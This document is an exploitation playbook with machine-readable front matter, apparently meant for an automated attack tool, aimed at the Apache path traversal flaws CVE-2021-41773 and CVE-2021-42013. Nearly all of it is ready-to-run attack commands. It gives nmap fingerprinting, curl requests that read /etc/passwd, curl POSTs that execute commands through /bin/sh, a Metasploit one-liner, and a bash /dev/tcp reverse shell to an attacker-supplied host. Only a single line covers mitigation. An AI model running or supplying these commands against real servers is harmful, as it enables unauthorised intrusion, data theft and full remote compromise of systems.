---
service: "apache"
attack_type: "path_traversal_rce"
success_rate: 0.78
tools: ["curl", "msfconsole", "nmap"]
ports: [80, 443, 8080]
prerequisites: ["Apache HTTP Server 2.4.49 or 2.4.50", "mod_cgi enabled", "CGI script accessible"]
exploit_template: "curl --path-as-is 'http://{target_ip}/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh' -d 'echo Content-Type: text/plain; echo; id'"
validation_signature: "uid=[0-9]+.*gid=[0-9]+"
mitigation: "Upgrade to Apache 2.4.51+"
cve_ids: ["CVE-2021-41773", "CVE-2021-42013"]
---

# Apache Path Traversal RCE (CVE-2021-41773 / CVE-2021-42013) Playbook

This playbook covers exploitation of the Apache HTTP Server path traversal
vulnerability that can lead to remote code execution.

## Overview

CVE-2021-41773 affects Apache 2.4.49 and allows path traversal attacks.
The initial fix was incomplete, leading to CVE-2021-42013 affecting 2.4.50.

## Affected Versions

- Apache HTTP Server 2.4.49 (CVE-2021-41773)
- Apache HTTP Server 2.4.50 (CVE-2021-42013)

## Prerequisites

1. Target running vulnerable Apache version
2. mod_cgi or mod_cgid enabled
3. Default filesystem layout or known document root

## Step 1: Version Detection

Command: `nmap -sV -p 80,443,8080 {target_ip}`

or

Command: `curl -I http://{target_ip}/`

Look for "Server: Apache/2.4.49" or "Apache/2.4.50"

## Step 2: Test Path Traversal

### For CVE-2021-41773 (Apache 2.4.49)

Command:
```bash
curl --path-as-is "http://{target_ip}/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
```

### For CVE-2021-42013 (Apache 2.4.50)

Command:
```bash
curl --path-as-is "http://{target_ip}/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd"
```

Expected: Contents of /etc/passwd

## Step 3: Remote Code Execution

### Using curl

For CVE-2021-41773:
```bash
curl --path-as-is -X POST "http://{target_ip}/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh" \
  -d 'echo Content-Type: text/plain; echo; id'
```

For CVE-2021-42013:
```bash
curl --path-as-is -X POST "http://{target_ip}/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/bin/sh" \
  -d 'echo Content-Type: text/plain; echo; id'
```

### Using Metasploit

```
msfconsole -q -x "use exploit/multi/http/apache_normalize_path_rce; set RHOSTS {target_ip}; set LHOST {lhost}; run"
```

## Validation

Success signatures:
- `uid=` in response body
- `www-data` or `apache` user context
- Successful command output returned

## Failure Modes

1. **404 Not Found**: Path does not exist or directory listing disabled
2. **403 Forbidden**: mod_cgi not enabled or access denied
3. **Wrong version**: Only 2.4.49 and 2.4.50 vulnerable
4. **Patched**: Updated to 2.4.51+
5. **Non-standard paths**: Document root in unexpected location

## Reverse Shell

Once RCE confirmed:

```bash
curl --path-as-is -X POST "http://{target_ip}/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh" \
  -d 'echo Content-Type: text/plain; echo; bash -i >& /dev/tcp/{lhost}/4444 0>&1'
```

## References

- https://www.rapid7.com/db/modules/exploit/multi/http/apache_normalize_path_rce
- https://httpd.apache.org/security/vulnerabilities_24.html
- CVE-2021-41773
- CVE-2021-42013
